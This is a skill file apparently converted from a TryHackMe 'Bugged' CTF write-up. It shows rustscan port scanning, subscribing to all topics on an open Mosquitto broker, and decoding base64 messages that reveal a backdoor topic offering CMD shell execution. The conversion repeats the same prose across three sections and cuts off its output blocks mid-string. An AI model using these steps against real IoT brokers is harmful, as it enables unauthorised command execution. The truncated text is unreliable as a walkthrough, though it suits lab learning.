---
id: challenge-bugged-3c59db
name: Bugged
description: Welcome to my another writeup! In this TryHackMe Bugged room, you'll learn: MQTT enumeration & exploitation and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: misc
triggers: [bugged, encoding, tryhackme]
tools: [file, john]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-20d70edee2c6
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Bugged

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-20d70edee2c6.json` (`TECH-5F4CE906B2FB5BB6`)
**Source validation:** `imported`

## When to use

- Bugged
- encoding
- TryHackMe

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 1 port is opened: Open Ports | Service 1883 | MQTT (Mosquitto)

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|15:29:10(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|15:32:51(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 1883/tcp open mosquitto version 2.0.14 syn-ack | mqtt-subscribe: | Topics and their most recent payloads: | $SYS/broker/publish/bytes/sent: 292 | $SYS/broker/store/messages/count: 34 | $SYS/broker

### 2. MQTT (Mosquitto) on Port 1883

In here, we see there's one of the IoT protocols: MQTT. MQTT stands for MQ Telemetry Transport. It is a publish/subscribe, extremely simple and lightweight messaging protocol, designed for constrained devices and low-bandwidth, high-latency or unreliable networks. The design principles are to minimise network bandwidth and device resource requirements whilst also attempting to ensure reliability and some degree of assurance of delivery. These principles also turn out to make the protocol ideal o Documented artifact: yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlZ2lzdGVyZWRfY29tbWFuZHMiOlsiSEVMUCIsIkNNRCIsIlNZUyJdLCJwdWJfdG9waWMiOiJVNHZ5cU5sUXRmLzB2b3ptYVp5TFQvMTVIOVRGNkNIZy9wdWIiLCJzdWJfdG9waWMiOiJYRDJyZlI5QmV6L0dxTXBSU0VvYmgvVHZMUWVoTWcwRS9zdWIifQ==

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|15:45:33(HKT)] └> mosquitto_sub -h $RHOSTS -t '#' -v storage/thermostat {"id":17080218027943052895,"temperature":23.488384} frontdeck/camera {"id":18006163071683210625,"yaxis":129.00482,"xaxis":87.10443,"zoom":3.5009263,"movement":false} patio/lights {"id":11023791655233295504,"color":"GREEN","status":"ON"} kitchen/toaster {"id":13560199698833326201,"in_use":false,"temperature":143.5374,"toast_time":269} livingroom/speaker {"id":5863489747759744

### 3. Exploitation

Next, we can use mosquitto_sub to subscribe to those topics: Then, use mosquitto_pub to publish that topic: Subscribe: We see more base64 encoded string! Again, decode it: Oh! We got something! When we send a message to XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub *without base64 encoded*, it returns: And the format: With that said, we need to provide the id, cmd, and arg in base64. Let's get the HELP output, as we wanna know what that topic can do: Decoded: JSON beautified: Hmm... Let's try to run SYS

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|16:08:55(HKT)]
└> mosquitto_sub -h $RHOSTS -t 'U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub' -t 'XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub' -v
```

**Expected:** Invalid message format. ... ┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|16:14:03(HKT)] └> echo 'eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlc3BvbnNlIjoiTWVzc2FnZSBmb3JtYXQ6XG4gICAgQmFzZTY0KHtcbiAgICAgICAgXCJpZFwiOiBcIjxCYWNrZG9vciBJRD5cIixcbiAgICAgICAgXCJjbWRcIjogXCI8Q29tbWFuZD5cIixcbiAgICAgICAgXCJhcmdcIjogXCI8YXJnPlwiLFxuICAgIH0pXG5cbkNvbW1hbmRzOlxuICAgIEhFTFA6IERpc3BsYXkgaGVscCBtZXNzYWdlICh0YWtlcyBubyBhcmcpXG4gICAgQ01EOiBSdW4gYSBzaGVsbCBjb21tYW5kXG4gICAgU1lTOiBSZXR1c

### 4. Exploitation (command 2)

Next, we can use mosquitto_sub to subscribe to those topics: Then, use mosquitto_pub to publish that topic: Subscribe: We see more base64 encoded string! Again, decode it: Oh! We got something! When we send a message to XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub *without base64 encoded*, it returns: And the format: With that said, we need to provide the id, cmd, and arg in base64. Let's get the HELP output, as we wanna know what that topic can do: Decoded: JSON beautified: Hmm... Let's try to run SYS

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|16:09:24(HKT)]
└> mosquitto_pub -h $RHOSTS -t 'XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub' -m 'HELP'
```

**Expected:** Invalid message format. ... ┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|16:14:03(HKT)] └> echo 'eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlc3BvbnNlIjoiTWVzc2FnZSBmb3JtYXQ6XG4gICAgQmFzZTY0KHtcbiAgICAgICAgXCJpZFwiOiBcIjxCYWNrZG9vciBJRD5cIixcbiAgICAgICAgXCJjbWRcIjogXCI8Q29tbWFuZD5cIixcbiAgICAgICAgXCJhcmdcIjogXCI8YXJnPlwiLFxuICAgIH0pXG5cbkNvbW1hbmRzOlxuICAgIEhFTFA6IERpc3BsYXkgaGVscCBtZXNzYWdlICh0YWtlcyBubyBhcmcpXG4gICAgQ01EOiBSdW4gYSBzaGVsbCBjb21tYW5kXG4gICAgU1lTOiBSZXR1c

### 5. Exploitation (command 3)

Next, we can use mosquitto_sub to subscribe to those topics: Then, use mosquitto_pub to publish that topic: Subscribe: We see more base64 encoded string! Again, decode it: Oh! We got something! When we send a message to XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub *without base64 encoded*, it returns: And the format: With that said, we need to provide the id, cmd, and arg in base64. Let's get the HELP output, as we wanna know what that topic can do: Decoded: JSON beautified: Hmm... Let's try to run SYS Documented artifact: XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub HELP U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub SW52YWxpZCBtZXNzYWdlIGZvcm1hdC4KRm9ybWF0OiBiYXNlNjQoeyJpZCI6ICI8YmFja2Rvb3IgaWQ+IiwgImNtZCI6ICI8Y29tbWFuZD4iLCAiYXJnIjogIjxhcmd1bWVudD4ifSk=

**Expected:** Invalid message format. ... ┌[siunam♥earth]-(~/ctf/thm/ctf/Bugged)-[2023.03.10|16:14:03(HKT)] └> echo 'eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlc3BvbnNlIjoiTWVzc2FnZSBmb3JtYXQ6XG4gICAgQmFzZTY0KHtcbiAgICAgICAgXCJpZFwiOiBcIjxCYWNrZG9vciBJRD5cIixcbiAgICAgICAgXCJjbWRcIjogXCI8Q29tbWFuZD5cIixcbiAgICAgICAgXCJhcmdcIjogXCI8YXJnPlwiLFxuICAgIH0pXG5cbkNvbW1hbmRzOlxuICAgIEhFTFA6IERpc3BsYXkgaGVscCBtZXNzYWdlICh0YWtlcyBubyBhcmcpXG4gICAgQ01EOiBSdW4gYSBzaGVsbCBjb21tYW5kXG4gICAgU1lTOiBSZXR1c

## Placeholders to review

`HKT`, `RHOSTS`, `HELP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
